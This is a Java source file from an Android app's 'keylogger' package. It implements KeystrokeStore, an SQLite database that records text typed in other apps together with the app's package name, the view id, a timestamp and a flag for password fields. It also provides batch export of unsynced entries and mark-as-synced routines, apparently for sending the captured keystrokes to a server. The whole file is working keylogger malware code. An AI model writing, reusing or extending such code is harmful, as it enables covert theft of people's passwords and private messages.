package com.fason.app.engine.keylogger;

import android.content.ContentValues;
import android.content.Context;
import android.database.Cursor;
import android.database.sqlite.SQLiteDatabase;
import android.database.sqlite.SQLiteOpenHelper;
import android.util.Log;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;

import org.json.JSONArray;
import org.json.JSONObject;

public final class KeystrokeStore extends SQLiteOpenHelper {
    private static final String TAG = "KeystrokeStore";
    private static final String DB_NAME = "fason_keylogger.db";
    private static final int DB_VERSION = 4;
    private static final int MAX_ENTRIES = 5000;

    private static final String TABLE = "keystrokes";
    private static final String COL_ID = "id";
    private static final String COL_PACKAGE = "package";
    private static final String COL_KEY_TEXT = "key_text";
    private static final String COL_IS_PASSWORD = "is_password";
    private static final String COL_EVENT_TYPE = "event_type";
    private static final String COL_INPUT_TYPE = "input_type";
    private static final String COL_VIEW_ID = "view_id";
    private static final String COL_TIMESTAMP = "timestamp";
    private static final String COL_SYNCED = "synced";

    private static final String IDX_TIMESTAMP = "idx_keystrokes_timestamp";
    private static final String IDX_SYNCED = "idx_keystrokes_synced";
    private static final String IDX_TYPE = "idx_keystrokes_type";

    private static volatile KeystrokeStore instance;

    public static synchronized KeystrokeStore getInstance(@NonNull Context ctx) {
        if (instance == null) {
            instance = new KeystrokeStore(ctx.getApplicationContext());
        }
        return instance;
    }

    private KeystrokeStore(@NonNull Context ctx) {
        super(ctx, DB_NAME, null, DB_VERSION);
    }

    @Override
    public void onCreate(SQLiteDatabase db) {
        db.execSQL(
                "CREATE TABLE "
                        + TABLE
                        + " ("
                        + COL_ID
                        + " INTEGER PRIMARY KEY AUTOINCREMENT, "
                        + COL_PACKAGE
                        + " TEXT NOT NULL, "
                        + COL_KEY_TEXT
                        + " TEXT NOT NULL, "
                        + COL_IS_PASSWORD
                        + " INTEGER NOT NULL DEFAULT 0, "
                        + COL_EVENT_TYPE
                        + " TEXT NOT NULL DEFAULT 'text', "
                        + COL_INPUT_TYPE
                        + " INTEGER NOT NULL DEFAULT 0, "
                        + COL_VIEW_ID
                        + " TEXT, "
                        + COL_TIMESTAMP
                        + " INTEGER NOT NULL, "
                        + COL_SYNCED
                        + " INTEGER NOT NULL DEFAULT 0)");
        db.execSQL("CREATE INDEX " + IDX_TIMESTAMP + " ON " + TABLE + "(" + COL_TIMESTAMP + ")");
        db.execSQL("CREATE INDEX " + IDX_SYNCED + " ON " + TABLE + "(" + COL_SYNCED + ")");
        db.execSQL("CREATE INDEX " + IDX_TYPE + " ON " + TABLE + "(" + COL_EVENT_TYPE + ")");
    }

    @Override
    public void onUpgrade(SQLiteDatabase db, int oldVersion, int newVersion) {

        if (oldVersion < 2) {
            try {
                db.execSQL(
                        "ALTER TABLE "
                                + TABLE
                                + " ADD COLUMN "
                                + COL_EVENT_TYPE
                                + " TEXT NOT NULL DEFAULT 'text'");
            } catch (Exception e) {
                Log.w(TAG, "Migration v1->v2 failed (column may already exist)", e);
            }
        }

        if (oldVersion < 3) {
            try {
                db.execSQL(
                        "CREATE INDEX IF NOT EXISTS "
                                + IDX_TIMESTAMP
                                + " ON "
                                + TABLE
                                + "("
                                + COL_TIMESTAMP
                                + ")");
                db.execSQL(
                        "CREATE INDEX IF NOT EXISTS "
                                + IDX_SYNCED
                                + " ON "
                                + TABLE
                                + "("
                                + COL_SYNCED
                                + ")");
                db.execSQL(
                        "CREATE INDEX IF NOT EXISTS "
                                + IDX_TYPE
                                + " ON "
                                + TABLE
                                + "("
                                + COL_EVENT_TYPE
                                + ")");
            } catch (Exception e) {
                Log.w(TAG, "Migration v2->v3 failed", e);
            }
        }

        if (oldVersion < 4) {
            try {
                db.execSQL(
                        "ALTER TABLE "
                                + TABLE
                                + " ADD COLUMN "
                                + COL_INPUT_TYPE
                                + " INTEGER NOT NULL DEFAULT 0");
            } catch (Exception e) {
                Log.w(TAG, "Migration v3->v4 (input_type) failed (column may already exist)", e);
            }
            try {
                db.execSQL("ALTER TABLE " + TABLE + " ADD COLUMN " + COL_VIEW_ID + " TEXT");
            } catch (Exception e) {
                Log.w(TAG, "Migration v3->v4 (view_id) failed (column may already exist)", e);
            }
        }
    }

    public long insert(
            @NonNull String pkg,
            @NonNull String text,
            boolean isPassword,
            @Nullable String eventType,
            int inputType,
            @Nullable String viewId,
            long timestamp) {
        try {
            SQLiteDatabase db = getWritableDatabase();
            ContentValues cv = new ContentValues();
            cv.put(COL_PACKAGE, pkg);
            cv.put(COL_KEY_TEXT, text);
            cv.put(COL_IS_PASSWORD, isPassword ? 1 : 0);
            cv.put(COL_EVENT_TYPE, eventType != null ? eventType : "text");
            cv.put(COL_INPUT_TYPE, inputType);
            cv.put(COL_VIEW_ID, viewId);
            cv.put(COL_TIMESTAMP, timestamp);
            cv.put(COL_SYNCED, 0);
            long id = db.insert(TABLE, null, cv);
            if (id > 0 && id % 100 == 0) trim(db);
            return id;
        } catch (Exception e) {
            Log.w(TAG, "insert failed", e);
            return -1;
        }
    }

    @NonNull
    public JSONArray getUnsynced(int batchSize) {
        JSONArray out = new JSONArray();
        try {
            SQLiteDatabase db = getReadableDatabase();
            Cursor cur =
                    db.query(
                            TABLE,
                            null,
                            COL_SYNCED + "=0",
                            null,
                            null,
                            null,
                            COL_TIMESTAMP + " ASC",
                            String.valueOf(batchSize));
            if (cur == null) return out;
            try {
                while (cur.moveToNext()) {
                    try {
                        JSONObject o = new JSONObject();
                        o.put("dbId", cur.getLong(cur.getColumnIndexOrThrow(COL_ID)));
                        o.put("package", cur.getString(cur.getColumnIndexOrThrow(COL_PACKAGE)));
                        o.put("keyText", cur.getString(cur.getColumnIndexOrThrow(COL_KEY_TEXT)));
                        o.put(
                                "isPassword",
                                cur.getInt(cur.getColumnIndexOrThrow(COL_IS_PASSWORD)) == 1);
                        o.put(
                                "eventType",
                                cur.getString(cur.getColumnIndexOrThrow(COL_EVENT_TYPE)));
                        o.put("inputType", cur.getInt(cur.getColumnIndexOrThrow(COL_INPUT_TYPE)));
                        o.put("viewId", cur.getString(cur.getColumnIndexOrThrow(COL_VIEW_ID)));
                        o.put("timestamp", cur.getLong(cur.getColumnIndexOrThrow(COL_TIMESTAMP)));
                        out.put(o);
                    } catch (Exception ignored) {
                    }
                }
            } finally {
                cur.close();
            }
        } catch (Exception e) {
            Log.w(TAG, "getUnsynced failed", e);
        }
        return out;
    }

    public void markSynced(@Nullable JSONArray dbIds) {
        if (dbIds == null || dbIds.length() == 0) return;
        try {
            SQLiteDatabase db = getWritableDatabase();
            int n = dbIds.length();
            String[] ids = new String[n];
            StringBuilder placeholders = new StringBuilder();
            for (int i = 0; i < n; i++) {
                ids[i] = String.valueOf(dbIds.getLong(i));
                if (i > 0) placeholders.append(",");
                placeholders.append("?");
            }
            db.execSQL(
                    "UPDATE "
                            + TABLE
                            + " SET "
                            + COL_SYNCED
                            + "=1 WHERE "
                            + COL_ID
                            + " IN ("
                            + placeholders
                            + ")",
                    ids);
        } catch (Exception e) {
            Log.w(TAG, "markSynced failed", e);
        }
    }

    @NonNull
    public JSONArray getAll(int limit, @Nullable String eventTypeFilter) {
        JSONArray out = new JSONArray();
        try {
            SQLiteDatabase db = getReadableDatabase();
            boolean hasFilter = eventTypeFilter != null && !eventTypeFilter.isEmpty();
            Cursor cur =
                    db.query(
                            TABLE,
                            null,
                            hasFilter ? COL_EVENT_TYPE + "=?" : null,
                            hasFilter ? new String[] {eventTypeFilter} : null,
                            null,
                            null,
                            COL_TIMESTAMP + " DESC",
                            String.valueOf(limit));
            if (cur == null) return out;
            try {
                while (cur.moveToNext()) {
                    try {
                        JSONObject o = new JSONObject();
                        o.put("package", cur.getString(cur.getColumnIndexOrThrow(COL_PACKAGE)));
                        o.put("keyText", cur.getString(cur.getColumnIndexOrThrow(COL_KEY_TEXT)));
                        o.put(
                                "isPassword",
                                cur.getInt(cur.getColumnIndexOrThrow(COL_IS_PASSWORD)) == 1);
                        o.put(
                                "eventType",
                                cur.getString(cur.getColumnIndexOrThrow(COL_EVENT_TYPE)));
                        o.put("inputType", cur.getInt(cur.getColumnIndexOrThrow(COL_INPUT_TYPE)));
                        o.put("viewId", cur.getString(cur.getColumnIndexOrThrow(COL_VIEW_ID)));
                        o.put("timestamp", cur.getLong(cur.getColumnIndexOrThrow(COL_TIMESTAMP)));
                        out.put(o);
                    } catch (Exception ignored) {
                    }
                }
            } finally {
                cur.close();
            }
        } catch (Exception e) {
            Log.w(TAG, "getAll failed", e);
        }
        return out;
    }

    public void clearAll() {
        try {
            SQLiteDatabase db = getWritableDatabase();
            db.delete(TABLE, null, null);
        } catch (Exception e) {
            Log.w(TAG, "clearAll failed", e);
        }
    }

    public int getUnsyncedCount() {
        try (Cursor cur =
                getReadableDatabase()
                        .rawQuery(
                                "SELECT COUNT(*) FROM " + TABLE + " WHERE " + COL_SYNCED + "=0",
                                null)) {
            return cur.moveToFirst() ? cur.getInt(0) : 0;
        } catch (Exception e) {
            Log.w(TAG, "getUnsyncedCount failed", e);
            return 0;
        }
    }

    public int getTotalCount() {
        try (Cursor cur = getReadableDatabase().rawQuery("SELECT COUNT(*) FROM " + TABLE, null)) {
            return cur.moveToFirst() ? cur.getInt(0) : 0;
        } catch (Exception e) {
            Log.w(TAG, "getTotalCount failed", e);
            return 0;
        }
    }

    private void trim(@NonNull SQLiteDatabase db) {
        try {
            int count = 0;
            try (Cursor cur = db.rawQuery("SELECT COUNT(*) FROM " + TABLE, null)) {
                if (cur.moveToFirst()) count = cur.getInt(0);
            }
            if (count > MAX_ENTRIES) {
                int surplus = count - MAX_ENTRIES;
                db.execSQL(
                        "DELETE FROM "
                                + TABLE
                                + " WHERE "
                                + COL_ID
                                + " IN ("
                                + "SELECT "
                                + COL_ID
                                + " FROM "
                                + TABLE
                                + " ORDER BY "
                                + COL_TIMESTAMP
                                + " ASC LIMIT "
                                + surplus
                                + ")");
            }
        } catch (Exception ignored) {
        }
    }
}
